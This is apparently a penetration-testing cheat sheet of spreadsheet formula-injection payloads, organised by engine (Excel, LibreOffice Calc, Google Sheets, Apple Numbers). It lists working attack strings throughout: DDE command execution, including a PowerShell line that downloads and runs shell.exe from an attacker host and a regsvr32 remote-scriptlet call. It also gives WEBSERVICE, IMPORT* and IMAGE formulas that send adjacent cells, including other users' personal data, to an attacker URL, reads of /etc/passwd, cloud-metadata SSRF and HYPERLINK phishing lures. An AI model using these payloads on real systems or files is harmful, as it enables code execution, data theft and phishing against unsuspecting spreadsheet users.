# Payloads by Engine & Impact

The catalog (`03`) is organized by technique; this file is organized by **engine**, so you
can jump to the one that opens your target's export and see exactly what it can and cannot
do. Match payload to engine or you waste the shot.

Legend: `‹…›` placeholder · `▸` · `⚑` · `★`. ⚑ All DDE/command-exec, local-file-read, and
server-side-RCE payloads are **lab/authorized-only** — they execute on a real workstation
or the target's servers when the file is opened/rendered.

---

## Capability matrix

| Capability | Excel | LibreOffice Calc | Google Sheets | Apple Numbers |
|---|---|---|---|---|
| Formula leads `= + - @` | ✅ | ✅ | ✅ | ✅ |
| `HYPERLINK` (phish/exfil on click) | ✅ | ✅ | ✅ | ✅ |
| `WEBSERVICE` (HTTP GET exfil/SSRF) | ⚠ 2013–2016, restricted since | ✅ | ❌ | ❌ |
| `WEBSERVICE("file://")` local read | ❌ | ✅ ★ | ❌ | ❌ |
| `IMPORTXML/DATA/HTML/FEED/RANGE` (SSRF/exfil) | ❌ | ❌ | ✅ ★ | ❌ |
| `IMAGE("http://…")` silent fetch | ❌ (local only) | ⚠ | ✅ ★ | ❌ |
| DDE → command execution | ✅ ★ (prompts/disabled by default) | ✅ (`DDE()`) | ❌ | ❌ |
| Prompts before external/DDE | Protected View + enable + DDE prompt | update-links prompt | external-access prompt | remote-content prompt |

⚠ = version/config-dependent. "Silent" always means *after* any first-time approval.

---

## Microsoft Excel

Highest ceiling because of **DDE** → command execution; but the most prompts.

**▸ DDE command execution ★** (⚑ disabled by default since 2017; needs DDE-launch enabled
or an old build + the victim clicking through Protected View, "enable content", and the DDE
"start application?" dialog).
```
=cmd|'/c calc'!A1
=cmd|'/C calc.exe'!A0
=cmd|'/C powershell IEX(wget http://‹YOUR-HOST›/shell.exe)'!A0
@SUM(1+1)*cmd|'/C calc'!A0
=2+5+cmd|' /C calc'!A0
=rundll32|'URL.dll,OpenURL calc.exe'!A
```

**▸ `MSEXCEL` friendlier-dialog service.**
```
=MSEXCEL|'\..\..\..\Windows\System32\regsvr32 /s /n /u /i:http://‹host›/x.sct scrobj.dll'!A1
```

**▸ `HYPERLINK` exfil/phish ★** (no DDE needed; one click; works in every build).
```
=HYPERLINK("http://‹YOUR-HOST›/l?x="&A1&","&B1,"Open report")
=HYPERLINK("http://‹YOUR-HOST›/login","⚠ Re-verify your account")
```

**▸ `WEBSERVICE`/`FILTERXML`** — present Excel 2013–2016 (now restricted); treat as
LibreOffice-style when it works.
```
=WEBSERVICE("http://‹YOUR-HOST›/?x="&A1)
```

**▸ Remote-DDE delivery** via Power Query / RTD (small file fetches the real payload;
AV-evasive). Reference an external query source that returns the DDE string.

⚑ **Protected View** opens downloaded files read-only — the victim must "Enable Editing"
then "Enable Content". `HYPERLINK` fires after editing is enabled; DDE needs the extra
prompt. Lead with `HYPERLINK`/exfil for realistic impact, keep DDE as the RCE ceiling.

---

## LibreOffice / OpenOffice Calc

Best **non-Windows** target: HTTP egress **and** local file read without DDE.

**▸ `WEBSERVICE` HTTP exfil/SSRF ★.**
```
=WEBSERVICE("http://‹YOUR-HOST›/?x="&A1)
=WEBSERVICE(CONCATENATE("http://‹YOUR-HOST›/?x=",A1,B1,C1))
=IFERROR(WEBSERVICE("http://‹YOUR-HOST›/?x="&A1),"")
```

**▸ `WEBSERVICE("file://")` local file read ★.**
```
=WEBSERVICE("file:///etc/passwd")
=WEBSERVICE("file:///C:/Windows/win.ini")
```

**▸ Read-then-exfil chain ★.**
```
=WEBSERVICE(CONCATENATE("http://‹YOUR-HOST›/f?d=",ENCODEURL(WEBSERVICE("file:///etc/passwd"))))
```

**▸ `DDE()` function (command exec).**
```
=DDE("cmd";"/C calc";"__DdeLink_60_870516294")
DDE("cmd";"/C calc";"!A0")A0
```
⚑ LibreOffice prompts to "update links" on open; a careless click runs it. `com.sun.star`
/ Basic macro vectors exist but require lowered macro security.

**▸ `HYPERLINK` exfil/phish** — same as Excel.

---

## Google Sheets

Cloud engine; no DDE/file/`WEBSERVICE`, but `IMPORT*`/`IMAGE` are a rich SSRF + exfil
surface, fetched from Google's servers (external SSRF) or the target's (server-side).

**▸ Exfil via `IMPORT*` (append cell data to the URL) ★.**
```
=IMPORTXML(CONCAT("http://‹YOUR-HOST›/?v=",CONCATENATE(A2:E2)),"//a")
=IFERROR(IMPORTDATA(CONCAT("http://‹YOUR-HOST›/save/",JOIN(",",B3:B18))),"")
=IMPORTHTML(CONCAT("http://‹YOUR-HOST›/?v=",A1),"table",1)
=IMPORTFEED(CONCAT("http://‹YOUR-HOST›/rss?v=",A1))
```

**▸ `IMAGE` silent-fetch exfil ★** (no click; quietest channel).
```
=IMAGE("http://‹YOUR-HOST›/p.png?x="&A1)
```

**▸ SSRF (external / internal-if-server-side).**
```
=IMPORTXML("http://‹INTERNAL-OR-CANARY›/","//a")
=IMPORTDATA("http://169.254.169.254/latest/meta-data/")       (authorized-only, server-side)
=IMAGE("http://‹INTERNAL›/ping.png")
```

**▸ Cross-document pull.**
```
=IMPORTRANGE("‹PRIVATE-SHEET-URL›","Sheet1!A1:Z100")
```

**▸ Live re-exfil on recalc ★.**
```
=IMAGE("http://‹YOUR-HOST›/p?x="&TEXTJOIN(",",1,A:A))
```

⚑ GS shows an **"Allow access"** prompt the first time a formula contacts an external
resource; after approval it recalcs and re-fetches silently. ⚑ Google **Forms** auto-
prefixes `'` to formula answers — but a **CSV import** into a sheet bypasses that, so
imported formulas are live (`02` round-trips).

---

## Apple Numbers

Opens CSVs that many victims receive. Formula leads and `HYPERLINK` work; no DDE,
`WEBSERVICE`, or `IMPORT*`. Impact ceiling is **phishing + local formula mischief**;
remote-content functions prompt.
```
=HYPERLINK("http://‹YOUR-HOST›/login","⚠ Action required")
=1+1          (confirm formula eval)
```
Include Numbers in reports when the victim population is Mac-heavy — a `HYPERLINK` phish
still lands.

---

## Cross-engine payloads (spray when you don't know the viewer)

A value that does *something* in most engines, for blind/second-order exports:
```
=HYPERLINK("http://‹YOUR-HOST›/?e=excel-or-calc-or-sheets-or-numbers&f=‹field›","view")
```
`HYPERLINK` is the only impactful function present in **all four** clients (needs a click).
For silent blind confirmation, send both a Sheets and a LibreOffice/Excel probe:
```
=IMPORTXML("http://‹YOUR-HOST›/?gs&f=‹field›","//a")        (fires in GS)
=WEBSERVICE("http://‹YOUR-HOST›/?lo&f=‹field›")             (fires in LO / legacy XL)
```

---

## Adjacent-cell exfiltration (how the data gets out)

The point of exfil in an export is the **other rows/columns** — frequently *other users'*
PII that the same report contains. Reference them explicitly:
```
=HYPERLINK("http://‹YOUR-HOST›/l?x="&A1&"|"&B1&"|"&C2,"open")   (specific neighbours)
=WEBSERVICE("http://‹YOUR-HOST›/l?x="&TEXTJOIN("|",TRUE,A1:F1)) (the whole row)
=IFERROR(IMPORTDATA(CONCAT("http://‹YOUR-HOST›/s/",JOIN(",",A2:A1000))),"")  (a whole column)
```
⚑ Your payload lands in *your* cell; `A1`/`B1`/ranges point at the surrounding data you
want. In a report, demonstrate against **your own** planted canary cells only.
